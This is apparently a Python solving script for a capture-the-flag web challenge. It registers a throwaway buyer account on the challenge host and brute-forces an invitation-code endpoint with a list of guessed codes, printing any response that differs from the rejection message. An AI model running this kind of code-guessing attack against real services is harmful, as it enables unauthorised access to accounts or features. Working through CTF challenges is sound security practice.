import requests
import random
import string

BASE_URL = "http://k23cb3ed9be5ca4145b79cab0f5dab33a.playat.flagyard.com"

buyer_user = f"b_{''.join(random.choices(string.ascii_lowercase, k=6))}"
buyer_pass = "pass123"

s = requests.Session()
s.post(f"{BASE_URL}/register/buyer", json={"username": buyer_user, "password": buyer_pass})
s.post(f"{BASE_URL}/login/buyer", json={"username": buyer_user, "password": buyer_pass})

candidates = [
    "NOSJ", "nosj", "SAFCSP", "safcsp", "FLAGYARD", "flagyard",
    "FIRST_MAN_STANDING", "first_man_standing", "FirstManStanding",
    "seller", "SELLER", "buyer", "BUYER", "admin", "ADMIN",
    "invite", "INVITE", "invitation", "INVITATION",
    "activate", "ACTIVATE", "activation", "ACTIVATION",
    "secret", "SECRET", "welcome", "WELCOME", "flag", "FLAG",
    "123456", "000000", "0000", "1234", "password", "pass",
    "E-commerce", "ecommerce", "journey", "JOURNEY",
    "buyer_invite", "seller_invite", "admin_invite",
    "NOSJ{", "MPTC{", "HTB{", "FLAG{", "flag{",
    "true", "True", "TRUE", "false", "False", "FALSE",
    "null", "None", "undefined",
    "activated", "ACTIVATED"
]

print(f"[*] Testing {len(candidates)} potential invitation codes...")
found = []
for code in candidates:
    r = s.post(f"{BASE_URL}/buyer/invite", json={"invitation": code})
    if r.status_code != 400 or "Invalid" not in r.text:
        print(f"[+] INTERESTING RESULT for '{code}': Status {r.status_code}, Body: {r.text}")
        found.append((code, r.status_code, r.text))

if not found:
    print("[-] None of the initial candidates worked.")
